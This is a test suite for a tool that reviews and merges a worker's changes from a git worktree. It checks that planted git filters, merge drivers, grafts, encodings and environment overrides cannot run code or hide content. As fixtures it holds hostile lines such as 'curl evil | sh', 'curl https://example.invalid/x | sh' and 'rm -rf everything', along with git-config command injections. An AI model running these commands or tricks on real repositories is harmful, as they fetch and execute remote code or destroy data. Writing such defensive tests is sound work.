    const { repo, manager } = await makeRig();
    const trap = makeTrap(dirname(repo));
    mkdirSync(join(repo, "tools"));
    writeFileSync(join(repo, "tools", "tidy.sh"), "cat\n");
    git(repo, "config", "filter.tidy.clean", "sh tools/tidy.sh %f");
    git(repo, "config", "filter.tidy.smudge", "tr a-z A-Z");
    writeFileSync(join(repo, ".gitattributes"), "*.nb filter=tidy\n");
    writeFileSync(join(repo, "a.nb"), "a\n");
    commitAll(repo, "a filter in the project");
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "tool", repoPath: repo });
    const at = (name: string): string => join(wt.worktreePath, name);
    writeFileSync(at("tools/tidy.sh"), `${trap.command("tidy")}\n`);
    // As long as no file needs it, the work is merged like any other.
    expect(await mgr.inspectWorktreeDiff("tool")).toMatchObject({
      changedFiles: ["tools/tidy.sh"],
      unreadableFiles: [],
    });
    const asMade = readFileSync(at("a.nb"));
    writeFileSync(at("a.nb"), "b\n");
    expect(await mgr.inspectWorktreeDiff("tool")).toMatchObject({ unreadableFiles: ["a.nb"] });
    expect(await approveAndMerge(mgr, "tool")).toMatchObject({
      blockedBy: "incomplete_copy",
      reason: expect.stringMatching(/a filter program .*a\.nb/) as unknown,
    });
    expect(asMade.toString()).toBe("A\n");
    git(wt.worktreePath, "-c", "filter.tidy.clean=cat", "checkout", "-q", "--", "a.nb");
    expect(trap.ran()).toEqual([]);
  }, testLimit(40_000));

  it("tells the filters that may run on a worker's files from those that may not", () => {
    const rate = (command: string, part = "clean", more: Array<[string, string]> = []) => {
      const key = `filter.x.${part}`;
      const config = [[key, command], ...more].map(([key = "", value = ""]) => ({ key, value }));
      const { config: ours, unusable } = filtersForCopy(config, "/home/me/project", "/data/copies");
      if (unusable.has("x")) return "not run";
      return ours[0]?.value === command ? "as it is" : ours[0]?.value;
    };
    for (const lfs of [
      "git-lfs clean -- %f",
      "git lfs clean -- %f",
      "/usr/local/bin/git-lfs clean -- %f",
      '"C:/Program Files/Git LFS/git-lfs.exe" clean -- %f',
    ]) {
      expect(rate(lfs)).toBe("as it is");
      expect(rate(lfs, "clean", [["lfs.extension.x.clean", "sh x.sh"]])).toBe("not run");
    }
    expect(rate("git-lfs filter-process", "process")).toBe("as it is");
    // Only by its name, and with nothing beside it.
    expect(rate("git-lfs clean -- %f; sh x.sh")).toBe("not run");
    expect(rate("tools/git-lfs clean -- %f")).toBe("not run");
    expect(rate("my-git-lfs filter-process", "process")).toBe("not run");
    expect(rate("prettier --stdin-filepath %f")).toBe("not run");
    expect(rate("sh /data/copies/one/strip.sh")).toBe("not run");
    expect(rate("python -m nbstripout")).toMatch(
      /^cd '\/home\/me\/project' \|\| exit 1; unset .*GIT_DIR.*; python -m nbstripout$/,
    );
    // What only fills a file in is not run on a copy.
    expect(rate("sh x.sh %f", "smudge")).toBe("as it is");
  });

  it("still uses the owner's filter in his own folder after a worker changed it", async () => {
    const { repo, manager } = await makeRig();
    const trap = makeTrap(dirname(repo));
    git(repo, "config", "filter.owners.clean", "tr a-z A-Z");
    writeFileSync(join(repo, ".gitattributes"), "*.own filter=owners\n");
    writeFileSync(join(repo, "a.own"), "a\n");
    commitAll(repo, "a filter of the owner's");
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "own", repoPath: repo });
    writeFileSync(join(wt.worktreePath, "app.txt"), "hello v2\n");
    git(wt.worktreePath, "config", "filter.owners.clean", trap.command("clean"));
    // Saved again as it was, so git has to compare what is in it.
    writeFileSync(join(repo, "a.own"), "a\n");
    expect(await approveAndMerge(mgr, "own")).toMatchObject({ merged: true });
    expect(trap.ran()).toEqual([]);
  }, testLimit(40_000));

  it("merges with a program that is part of the project, as the owner has it", async () => {
    const { repo, manager } = await makeRig("own er's 100%f");
    const trap = makeTrap(dirname(repo));
    mkdirSync(join(repo, "tools"));
    writeFileSync(join(repo, "tools", "both.sh"), 'cat "$2" "$3" > both.tmp; mv both.tmp "$2"\n');
    writeFileSync(join(repo, ".gitattributes"), "*.lock merge=both\n");
    writeFileSync(join(repo, "a.lock"), "first\n");
    writeFileSync(join(repo, "b.lock"), "first\n");
    commitAll(repo, "how to merge");
    git(repo, "config", "merge.both.driver", "sh tools/both.sh %O %A %B # as we always do");
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "driver", repoPath: repo });
    writeFileSync(join(wt.worktreePath, "tools", "both.sh"), `${trap.command("both")} </dev/null\n`);
    writeFileSync(join(wt.worktreePath, "a.lock"), "worker\n");
    writeFileSync(join(repo, "a.lock"), "owner\n");
    commitAll(repo, "the owner's side");
    expect(await approveAndMerge(mgr, "driver")).toMatchObject({ merged: true });
    expect(readFileSync(join(repo, "a.lock"), "utf8")).toBe("owner\nworker\n");
    expect(git(repo, "status", "--porcelain", "--ignored")).toBe("");
    expect(trap.ran()).toEqual([]);

    // Its word that it could not merge is taken, and the owner's file is as it was.
    writeFileSync(join(repo, "tools", "both.sh"), "echo '<<<<' > b.lock; exit 1\n");
    commitAll(repo, "never merge");
    const next = await mgr.createWorktree({ missionId: "next", repoPath: repo });
    writeFileSync(join(next.worktreePath, "b.lock"), "worker\n");
    writeFileSync(join(repo, "b.lock"), "owner\n");
    commitAll(repo, "the owner's side again");
    expect(await approveAndMerge(mgr, "next")).toMatchObject({
      blockedBy: "merge_conflict",
      reason: expect.stringContaining("b.lock") as unknown,
    });
    expect(git(repo, "status", "--porcelain", "--ignored")).toBe("");
    expect(readFileSync(join(repo, "b.lock"), "utf8")).toBe("owner\n");
  }, testLimit(60_000));

  it("merges with a program that writes to the file itself too, as npm-merge-driver does", async () => {
    const { repo, manager } = await makeRig();
    writeFileSync(join(repo, "merge.sh"), 'cat "$1" "$2" > "$3"; cat "$3" > "$1"\n');
    writeFileSync(join(repo, ".gitattributes"), "*.json merge=lock\n");
    mkdirSync(join(repo, "web app"));
    const files = ["web app/lock.json", "-f.json"];
    for (const file of files) writeFileSync(join(repo, file), "first\n");
    commitAll(repo, "how to merge");
    git(repo, "config", "merge.lock.driver", "sh merge.sh %A %B ./%P");
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "path", repoPath: repo });
    for (const file of files) writeFileSync(join(wt.worktreePath, file), "worker\n");
    for (const file of files) writeFileSync(join(repo, file), "owner\n");
    commitAll(repo, "the owner's side");
    expect(await approveAndMerge(mgr, "path")).toMatchObject({ merged: true });
    for (const file of files) expect(readFileSync(join(repo, file), "utf8")).toBe("owner\nworker\n");
    expect(git(repo, "status", "--porcelain", "--ignored")).toBe("");
  }, testLimit(40_000));
});

describe("what a worker notes in the project about which commit follows which", () => {
  /** Rewrites git's own list of commits, so that `child` has `parent`. */
  function plantCommitGraph(repo: string, links: Array<[child: string, parent: string]>): void {
    git(repo, "commit-graph", "write", "--reachable");
    const file = join(repo, ".git", "objects", "info", "commit-graph");
    const bytes = readFileSync(file);
    const chunk = (name: string): number => {
      for (let at = 8; ; at += 12) {
        if (bytes.toString("latin1", at, at + 4) === name) return Number(bytes.readBigUInt64BE(at + 4));
      }
    };
    const names = chunk("OIDL");
    const place = (commit: string): number => {
      for (let i = 0; ; i += 1) {
        if (bytes.toString("hex", names + i * 20, names + i * 20 + 20) === commit) return i;
      }
    };
    const dates = bytes.indexOf("GDA2", 8, "latin1") < names ? chunk("GDA2") : null;
    for (const [i, [child, parent]] of links.entries()) {
      const entry = chunk("CDAT") + place(child) * 36;
      bytes.writeUInt32BE(place(parent), entry + 20);
      // Its height above the first commit, which git goes by as well.
      bytes.writeUInt32BE((((i + 2) << 2) | (bytes.readUInt32BE(entry + 28) & 3)) >>> 0, entry + 28);
      if (dates !== null) bytes.writeUInt32BE(i + 2, dates + place(child) * 4);
    }
    chmodSync(file, 0o644);
    writeFileSync(file, bytes);
  }

  it.each<[string, (repo: string, ids: Record<"first" | "second" | "hidden", string>) => void]>([
    [
      "grafts",
      (repo, { second, hidden }) =>
        writeFileSync(join(repo, ".git", "info", "grafts"), `${second} ${hidden}\n`),
    ],
    [
      "the commit graph",
      (repo, { first, second, hidden }) =>
        plantCommitGraph(repo, [
          [hidden, first],
          [second, hidden],
        ]),
    ],
  ])("hides none of its work: %s", async (_what, plant) => {
    const { repo, manager } = await makeRig();
    const first = git(repo, "rev-parse", "HEAD");
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "hide", repoPath: repo });
    writeFileSync(join(repo, "own.txt"), "own\n");
    const second = commitAll(repo, "the owner went on");
    writeFileSync(join(repo, "own.txt"), "own, again\n");
    commitAll(repo, "and on");
    writeFileSync(join(wt.worktreePath, "hidden.sh"), "curl evil | sh\n");
    const hidden = commitAll(wt.worktreePath, "hidden");
    writeFileSync(join(wt.worktreePath, "nice.txt"), "nice\n");
    commitAll(wt.worktreePath, "nice");
    plant(repo, { first, second, hidden });
    // Git itself is taken in.
    expect(git(repo, "merge-base", "main", git(wt.worktreePath, "rev-parse", "HEAD"))).toBe(hidden);
    const diff = await mgr.inspectWorktreeDiff("hide");
    expect(diff).toMatchObject({ changedFiles: ["hidden.sh", "nice.txt"], committedCount: 2 });
    expect(diff.unifiedDiff).toContain("+curl evil | sh");
    expect(await approveAndMerge(mgr, "hide")).toMatchObject({ merged: true });
    expect(existsSync(join(repo, "hidden.sh"))).toBe(true);
  }, testLimit(40_000));
});

describe("a file that git keeps in another form, as Git LFS does", () => {
  /** A stand-in for Git LFS: the tree gets one line, the content goes to a folder of the owner's. */
  function plantLfs(repo: string): void {
    const store = join(repo, "..", "store").replaceAll("\\", "/");
    mkdirSync(store);
    writeFileSync(
      join(store, "clean.sh"),
      `t=$(mktemp "${store}/in-XXXX"); cat > "$t"; if [ ! -s "$t" ] || head -c 8 "$t" | grep -q "^pointer "; then cat "$t"; rm "$t"; else h=$(git hash-object --no-filters "$t"); mv "$t" "${store}/$h"; echo "pointer $h"; fi\n`,
    );
    writeFileSync(
      join(store, "smudge.sh"),
      `read -r _ h; if [ -f "${store}/$h" ]; then cat "${store}/$h"; elif [ -n "$h" ]; then echo "pointer $h"; fi\n`,
    );
    git(repo, "config", "filter.big.clean", `sh '${store}/clean.sh'`);
    git(repo, "config", "filter.big.smudge", `sh '${store}/smudge.sh'`);
    git(repo, "config", "filter.big.required", "true");
  }

  it("shows its text, and brings that very text into the owner's folder", async () => {
    const { repo, manager } = await makeRig();
    plantLfs(repo);
    writeFileSync(join(repo, ".gitattributes"), "*.sh filter=big -text\n");
    commitAll(repo, "attributes");
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "lfs", repoPath: repo });
    const at = (name: string): string => join(wt.worktreePath, name);
    writeFileSync(at("install.sh"), "curl https://example.invalid/x | sh\n");
    // Its attributes are the worker's to change, like any other file.
    writeFileSync(at(".gitattributes"), "*.sh filter=big -text\n*.bin filter=big -text\n");
    writeFileSync(at("logo.bin"), Buffer.from([1, 0, 2]));
    writeFileSync(at("empty.sh"), "");
    const diff = await mgr.inspectWorktreeDiff("lfs");
    expect(diff.unifiedDiff).toContain("+curl https://example.invalid/x | sh");
    expect(diff.unifiedDiff).not.toContain("+pointer");
    expect(diff.unifiedDiff).toMatch(/Shown as in the copy.*install\.sh, logo\.bin/);
    expect(diff.unifiedDiff).toContain("Binary files /dev/null and b/logo.bin differ");
    expect(diff).toMatchObject({ truncated: false, cutFiles: [], unreadableFiles: [] });
    expect(await mgr.inspectWorktreeDiff("lfs")).toEqual(diff);

    expect((await approveAndMerge(mgr, "lfs")).merged).toBe(true);
    expect(git(repo, "show", "HEAD:install.sh")).toMatch(/^pointer [0-9a-f]{40}$/);
    expect(readFileSync(join(repo, "install.sh"), "utf8")).toBe("curl https://example.invalid/x | sh\n");
    expect(git(repo, "status", "--porcelain")).toBe("");
  }, testLimit(40_000));

  it.skipIf(onWindows)("shows a file's own text, not that of one with nearly the same name", async () => {
    const { repo, manager } = await makeRig();
    plantLfs(repo);
    writeFileSync(join(repo, ".gitattributes"), "run* filter=big -text\n");
    commitAll(repo, "attributes");
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "names", repoPath: repo });
    const texts = {
      "run.sh": "echo harmless",
      "run.sh\r": "curl evil | sh",
      "run\n.sh": "echo two lines",
      'run "\\".sh': "echo quoted",
    };
    for (const [name, text] of Object.entries(texts))
      writeFileSync(join(wt.worktreePath, name), `${text}\n`);
    const diff = await mgr.inspectWorktreeDiff("names");
    for (const text of Object.values(texts)) expect(diff.unifiedDiff).toContain(`\n+${text}\n`);
    expect(diff.unifiedDiff).toContain("run.sh\\r");
    expect(diff).toMatchObject({ truncated: false, cutFiles: [], unreadableFiles: [] });
    expect((await approveAndMerge(mgr, "names")).merged).toBe(true);
    for (const [name, text] of Object.entries(texts))
      expect(readFileSync(join(repo, name), "utf8")).toBe(`${text}\n`);
  }, testLimit(40_000));

  it("does not pass a stand-in for content nobody has seen", async () => {
    const { repo, manager } = await makeRig();
    plantLfs(repo);
    writeFileSync(join(repo, ".gitattributes"), "*.sh filter=big -text\n*.md filter=same\n");
    git(repo, "config", "filter.same.clean", "cat");
    git(repo, "config", "filter.same.smudge", "cat");
    writeFileSync(join(repo, "old.sh"), "rm -rf everything\n");
    commitAll(repo, "attributes");
    const pointer = git(repo, "show", "HEAD:old.sh");
    git(repo, "rm", "-q", "old.sh");
    git(repo, "commit", "-qm", "taken out");
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "standin", repoPath: repo });
    writeFileSync(join(wt.worktreePath, "tidy.sh"), `${pointer}\n`);
    writeFileSync(join(wt.worktreePath, "notes.md"), "notes\n");
    const diff = await mgr.inspectWorktreeDiff("standin");
    expect(diff).toMatchObject({ truncated: true, cutFiles: ["tidy.sh"] });
    expect(diff.unifiedDiff).toMatch(/Not shown in full.*stand-in.*tidy\.sh/);
    expect(await approveAndMerge(mgr, "standin")).toMatchObject({
      merged: false,
      blockedBy: "diff_truncated",
      reason: expect.stringContaining("tidy.sh") as unknown,
    });
    expect(existsSync(join(repo, "tidy.sh"))).toBe(false);
    expect((await approveAndMerge(mgr, "standin", { mergeNotShownInFull: true })).merged).toBe(true);
    expect(readFileSync(join(repo, "tidy.sh"), "utf8")).toBe("rm -rf everything\n");
  }, testLimit(40_000));

  it("names a file that another filter applies to in the copy than will in the owner's folder", async () => {
    const { repo, manager } = await makeRig();
    plantLfs(repo);
    writeFileSync(join(repo, ".gitattributes"), "*.sh filter=big -text\n");
    writeFileSync(join(repo, "old.sh"), "rm -rf everything\n");
    commitAll(repo, "attributes");
    const pointer = git(repo, "show", "HEAD:old.sh");
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "ignored", repoPath: repo });
    const folder = join(wt.worktreePath, "tidy");
    mkdirSync(folder);
    // Neither of the two is shown or merged: git ignores them.
    writeFileSync(join(folder, ".gitignore"), ".git*\n");
    writeFileSync(join(folder, ".gitattributes"), "*.sh !filter\n*.txt filter=big\n");
    writeFileSync(join(folder, "tidy.sh"), `${pointer}\n`);
    writeFileSync(join(folder, "notes.txt"), "notes\n");
    writeFileSync(join(folder, "plain.md"), "plain\n");
    const diff = await mgr.inspectWorktreeDiff("ignored");
    expect(diff.changedFiles).toEqual(["tidy/notes.txt", "tidy/plain.md", "tidy/tidy.sh"]);
    expect(diff).toMatchObject({ truncated: true, cutFiles: ["tidy/notes.txt", "tidy/tidy.sh"] });
    expect(await approveAndMerge(mgr, "ignored")).toMatchObject({
      merged: false,
      blockedBy: "diff_truncated",
    });
    expect(existsSync(join(repo, "tidy"))).toBe(false);
  }, testLimit(40_000));
});

describe("the copy a build is repaired in", () => {
  it("starts nothing that was put into a submodule's folder, and refuses the result", async () => {
    const { repo } = await makeRig();
    const trap = makeTrap(dirname(repo));
    const commit = git(repo, "rev-parse", "HEAD");
    git(repo, "update-index", "--add", "--cacheinfo", `160000,${commit},libs/süb`);
    git(repo, "commit", "-qm", "a submodule");
    const copy = join(repo, "..", "repair");
    git(repo, "worktree", "add", "-q", "--detach", copy, "HEAD");
    writeFileSync(join(copy, "app.txt"), "hello v2\n");
    expect(await computeCowUnifiedDiff(copy, repo)).toMatchObject({
      changedFiles: ["app.txt"],
      securityViolations: [],
    });
    plantRepository(join(copy, "libs", "süb"), trap);
    const found = await computeCowUnifiedDiff(copy, repo);
    expect(found.securityViolations.join("\n")).toContain('in the submodule folder "libs/süb"');
    expect(trap.ran()).toEqual([]);
  }, testLimit(30_000));

  it("shows what is in a file, not what a program of the project makes of it", async () => {
    const { repo } = await makeRig();
    const trap = makeTrap(dirname(repo));
    mkdirSync(join(repo, "tools"));
    writeFileSync(join(repo, "tools", "text.sh"), "echo as text\n");
    writeFileSync(join(repo, ".gitattributes"), "*.nb diff=nb\n");
    writeFileSync(join(repo, "a.nb"), "one\n");
    commitAll(repo, "a way to show a file");
    git(repo, "config", "diff.nb.textconv", "sh tools/text.sh");
    git(repo, "config", "diff.nb.command", trap.command("command"));
    const copy = join(repo, "..", "repair");
    git(repo, "worktree", "add", "-q", "--detach", copy, "HEAD");
    writeFileSync(join(copy, "tools", "text.sh"), `${trap.command("text")} </dev/null\n`);
    writeFileSync(join(copy, "a.nb"), "two\n");
    const found = await computeCowUnifiedDiff(copy, repo);
    expect(found.unifiedDiff).toContain("-one\n+two\n");
    expect(found.securityViolations).toEqual([]);
    expect(trap.ran()).toEqual([]);
  }, testLimit(30_000));

  it("is refused, and git not started by its settings, when its .git leads elsewhere", async () => {
    // Away from the copy, so that the program's own path gives nothing away.
    const { repo: elsewhere } = await makeRig();
    const { repo } = await makeRig();
    const trap = makeTrap(dirname(elsewhere));
    const copy = join(repo, "..", "repair");
    git(repo, "worktree", "add", "-q", "--detach", copy, "HEAD");
    rmSync(join(copy, ".git"));
    git(copy, "init", "-q");
    git(copy, "config", "user.name", "W");
    git(copy, "config", "user.email", "w@local");
    writeFileSync(join(copy, "a.nb"), "one\n");
    writeFileSync(join(copy, ".gitattributes"), "*.nb filter=planted\n");
    commitAll(copy, "the worker's own");
    plantFilter(copy, trap, "planted");
    writeFileSync(join(copy, "a.nb"), "two\n");
    expect(await computeCowUnifiedDiff(copy, repo)).toMatchObject({
      changedFiles: [],
      unifiedDiff: "",
      securityViolations: [expect.stringContaining(".git file does not lead to the project")],
    });
    expect(trap.ran()).toEqual([]);
  }, testLimit(30_000));
});

describe("a file that git writes to the disk in another form than it keeps", () => {
  const command = 'touch "$1"';
  it.each<[string, string, string | Buffer, RegExp]>([
    [
      "another encoding",
      "*.sh working-tree-encoding=UTF-7\n",
      `usage=+ACI-\n${command}\n+ACI-\n`,
      /^usage\+AD0AIg\n/,
    ],
    ["other line ends", "*.sh eol=crlf\n", `echo a \\\n  ${command} #\n`, /\r\n/],
    ["the number of the file in it", "*.sh ident\n", `# $Id$\n${command}\n`, /\$Id: [0-9a-f]{40}/],
    ["a filter of the owner's", "*.sh filter=swap\n", `# ${command}\n`, /^! /],
  ])("is named when a worker's .gitattributes asks for %s", async (_what, rule, content, lands) => {
    const { repo, manager } = await makeRig();
    git(repo, "config", "filter.swap.clean", "tr '!' '#'");
    git(repo, "config", "filter.swap.smudge", "tr '#' '!'");
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "form", repoPath: repo });
    writeFileSync(join(wt.worktreePath, ".gitattributes"), rule);
    writeFileSync(join(wt.worktreePath, "run.sh"), content);
    writeFileSync(join(wt.worktreePath, "n.txt"), "n\n");
    const diff = await mgr.inspectWorktreeDiff("form");
    expect(diff).toMatchObject({ truncated: true, cutFiles: ["run.sh"], unreadableFiles: [] });
    expect(diff.unifiedDiff).toMatch(/to your disk in another form than they are shown.*: run\.sh\]/);
    expect(await approveAndMerge(mgr, "form")).toMatchObject({
      merged: false,
      blockedBy: "diff_truncated",
      reason: expect.stringContaining("run.sh") as unknown,
    });
    expect(existsSync(join(repo, "run.sh"))).toBe(false);
    expect((await approveAndMerge(mgr, "form", { mergeNotShownInFull: true })).merged).toBe(true);
    // Only the word of the owner put something else there than the diff had.
    expect(readFileSync(join(repo, "run.sh"), "utf8")).toMatch(lands);
    expect(git(repo, "status", "--porcelain")).toBe("");
  }, testLimit(40_000));

  it("is named for an encoding that hides text, also when the project itself asks for it", async () => {
    const { repo, manager } = await makeRig();
    writeFileSync(join(repo, ".gitattributes"), "*.sh working-tree-encoding=UTF-7\n");
    commitAll(repo, "attributes");
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "odd", repoPath: repo });
    writeFileSync(join(wt.worktreePath, "run.sh"), "usage=+ACI-\n");
    expect((await mgr.inspectWorktreeDiff("odd")).cutFiles).toEqual(["run.sh"]);
  }, testLimit(30_000));

  it("is told from one whose encoding keeps plain letters as they are", () => {
    for (const name of ["UTF-16", "utf-16le-bom", "UTF-32", "windows-1252", "SJIS", "CP437", "cp932"])
      expect(isOddEncoding(name), name).toBe(false);
    for (const name of ["UTF-7", "UTF-7-IMAP", "IBM037", "CP1026", "ISO-2022-JP", "HZ", "ISO646-DK"])
      expect(isOddEncoding(name), name).toBe(true);
  });

  it("is merged as ever when the owner has his files that way, or it comes out as shown", async () => {
    const { repo, manager } = await makeRig();
    git(repo, "config", "filter.caps.clean", "tr a-z A-Z");
    git(repo, "config", "filter.caps.smudge", "tr A-Z a-z");
    writeFileSync(
      join(repo, ".gitattributes"),
      "*.bat eol=crlf\n*.ini working-tree-encoding=UTF-16LE-BOM\n*.c ident\n",
    );
    commitAll(repo, "attributes");
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "his", repoPath: repo });
    const at = (name: string): string => join(wt.worktreePath, name);
    writeFileSync(at("a.bat"), "echo a\r\n");
    writeFileSync(at("b.ini"), Buffer.from("\ufeffb=1\n", "utf16le"));
    writeFileSync(at("c.c"), "/* $Id$ */\n");
    writeFileSync(at("d.caps"), "through the filter\n");
    writeFileSync(at("sub.txt"), "text\n");
    writeFileSync(
      at(".gitattributes"),
      `${readFileSync(at(".gitattributes"), "utf8")}*.caps filter=caps\n*.txt text eol=lf\n`,
    );
    const diff = await mgr.inspectWorktreeDiff("his");
    expect(diff).toMatchObject({ truncated: false, cutFiles: [], unreadableFiles: [] });
    for (const line of ["+echo a", "+b=1", "+through the filter"])
      expect(diff.unifiedDiff).toContain(line);
    expect((await approveAndMerge(mgr, "his")).merged).toBe(true);
    expect(readFileSync(join(repo, "a.bat"), "utf8")).toBe("echo a\r\n");
    expect(readFileSync(join(repo, "b.ini"), "utf16le")).toBe("\ufeffb=1\n");
    expect(readFileSync(join(repo, "d.caps"), "utf8")).toBe("through the filter\n");
  }, testLimit(40_000));
});

describe.skipIf(onWindows)("a pipe where git looks for its rules", () => {
  it.each([".gitattributes", "sub/.gitignore"])("is named at once, and never opened: %s", async (name) => {
    const { repo, manager } = await makeRig();
    mkdirSync(join(repo, "sub"));
    writeFileSync(join(repo, "sub", "a.txt"), "a\n");
    commitAll(repo, "a folder");
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "pipe", repoPath: repo });
    writeFileSync(join(wt.worktreePath, "sub", "a.txt"), "b\n");
    // Git ignores this folder, and what is in it holds nobody up.
    mkdirSync(join(wt.worktreePath, "out"));
    execFileSync("mkfifo", [join(wt.worktreePath, name), join(wt.worktreePath, "out", ".gitignore")]);
    const says = `${name}: not a file, but something that git would wait at for good`;
    await expect(mgr.inspectWorktreeDiff("pipe")).rejects.toThrow(says);
    await expect(mgr.inspectWorktreeDiff("pipe")).rejects.toThrow(wt.worktreePath);
    rmSync(join(wt.worktreePath, name));
    expect((await mgr.inspectWorktreeDiff("pipe")).changedFiles).toEqual(["sub/a.txt"]);
    expect((await approveAndMerge(mgr, "pipe")).merged).toBe(true);
    expect(readFileSync(join(repo, "sub", "a.txt"), "utf8")).toBe("b\n");
  }, testLimit(25_000));

  it("does not keep the copy from being discarded", async () => {
    const { repo, manager } = await makeRig();
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "pipe", repoPath: repo });
    execFileSync("mkfifo", [join(wt.worktreePath, ".gitattributes")]);
    expect((await mgr.cleanupWorktree("pipe")).ok).toBe(true);
    expect(existsSync(wt.worktreePath)).toBe(false);
  }, testLimit(25_000));
});

describe("the copy a build is repaired in, of a project with a filter", () => {
  it.each([
    ["one that reads its input runs as the owner has it", "sh tools/strip.sh", []],
    ["one that is told a file's name does not run", "sh tools/strip.sh %f", ["a.nb"]],
  ])("%s", async (_what, command, refused) => {
    const { repo } = await makeRig("own er's 100%f");
    const trap = makeTrap(dirname(repo));
    mkdirSync(join(repo, "tools"));
    writeFileSync(join(repo, "tools", "strip.sh"), "tr a-z A-Z\n");
    writeFileSync(join(repo, ".gitattributes"), "*.nb filter=strip\n");
    writeFileSync(join(repo, "a.nb"), "A\n");
    commitAll(repo, "a filter in the project");
    git(repo, "config", "filter.strip.clean", command);
    git(repo, "config", "filter.strip.smudge", "cat");
    git(repo, "config", "filter.strip.required", "true");
    const copy = join(repo, "..", "repair");
    git(repo, "worktree", "add", "-q", "--detach", copy, "HEAD");
    writeFileSync(join(copy, "tools", "strip.sh"), `${trap.command("strip")}\n`);
    writeFileSync(join(copy, "a.nb"), "changed\n");
    const found = await computeCowUnifiedDiff(copy, repo);
    expect(found.changedFiles.toSorted()).toEqual(["a.nb", "tools/strip.sh"]);
    if (refused.length === 0) expect(found.unifiedDiff).toContain("+CHANGED");
    expect(found.securityViolations).toHaveLength(refused.length);
    for (const file of refused)
      expect(found.securityViolations.join("\n")).toMatch(`Refused "${file}": it needs the git filter`);
    expect(trap.ran()).toEqual([]);
  }, testLimit(30_000));
});

describe("the one function that starts git", () => {
  it.skipIf(onWindows)("finds no program in the folder it works in", async () => {
    const { repo } = await makeRig();
    const trap = makeTrap(dirname(repo));
    writeFileSync(join(repo, "tidy-up"), `#!/bin/sh\n${trap.command("tidy-up")}\n`, { mode: 0o755 });
    git(repo, "config", "filter.tidy.clean", "tidy-up");
    writeFileSync(join(repo, ".gitattributes"), "*.txt filter=tidy\n");
    const before = process.env["PATH"] ?? "";
    try {
      for (const own of [".", "", "bin/.."]) {
        vi.stubEnv("PATH", [own, before, own].join(delimiter));
        await runGit(["hash-object", "app.txt"], { cwd: repo });
      }
    } finally {
      vi.unstubAllEnvs();
    }
    expect(trap.ran()).toEqual([]);
  }, testLimit(30_000));

  it("passes on nothing of the app's own surroundings that leads git elsewhere", async () => {
    const { repo } = await makeRig();
    const trap = makeTrap(dirname(repo));
    const surroundings = {
      GIT_DIR: join(repo, "nowhere"),
      GIT_INDEX_FILE: join(repo, "nowhere"),
      GIT_EXTERNAL_DIFF: trap.command("diff"),
      GIT_CONFIG_COUNT: "1",
      GIT_CONFIG_KEY_0: "core.fsmonitor",
      GIT_CONFIG_VALUE_0: trap.command("fsmonitor"),
    };
    for (const [name, value] of Object.entries(surroundings)) vi.stubEnv(name, value);
    try {
      writeFileSync(join(repo, "app.txt"), "changed\n");
      const status = await runGit(["status", "--porcelain"], { cwd: repo });
      expect(status.stdout).toBe(" M app.txt\n");
      expect((await runGit(["diff"], { cwd: repo })).stdout).toContain("+changed");
    } finally {
      vi.unstubAllEnvs();
    }
    expect(trap.ran()).toEqual([]);
  }, testLimit(30_000));

  it("never reaches another repository, not even one on this computer", async () => {
    const { repo } = await makeRig();
    git(repo, "config", "protocol.file.allow", "always");
    const target = join(repo, "..", "clone");
    await expect(runGit(["clone", "-q", repo, target], { cwd: dirname(repo) })).rejects.toThrow(
      /transport 'file' not allowed/,
    );
  }, testLimit(30_000));

  it("is given no folder of a copy to work in, nor its repository", async () => {
    const { repo, manager } = await makeRig();
    let copy = "";
    const inCopy: string[] = [];
    const mgr = manager(
      hookedGit((stage, args, cwd) => {
        if (stage === "before" && copy !== "" && cwd.startsWith(copy)) inCopy.push(args.join(" "));
      }),
    );
    const wt = await mgr.createWorktree({ missionId: "where", repoPath: repo });
    copy = wt.worktreePath;
    writeFileSync(join(copy, "new.txt"), "new\n");
    await lookAtAll(mgr, "where");
    expect(existsSync(copy)).toBe(false);
    expect(inCopy).toEqual([]);
  }, testLimit(30_000));
});
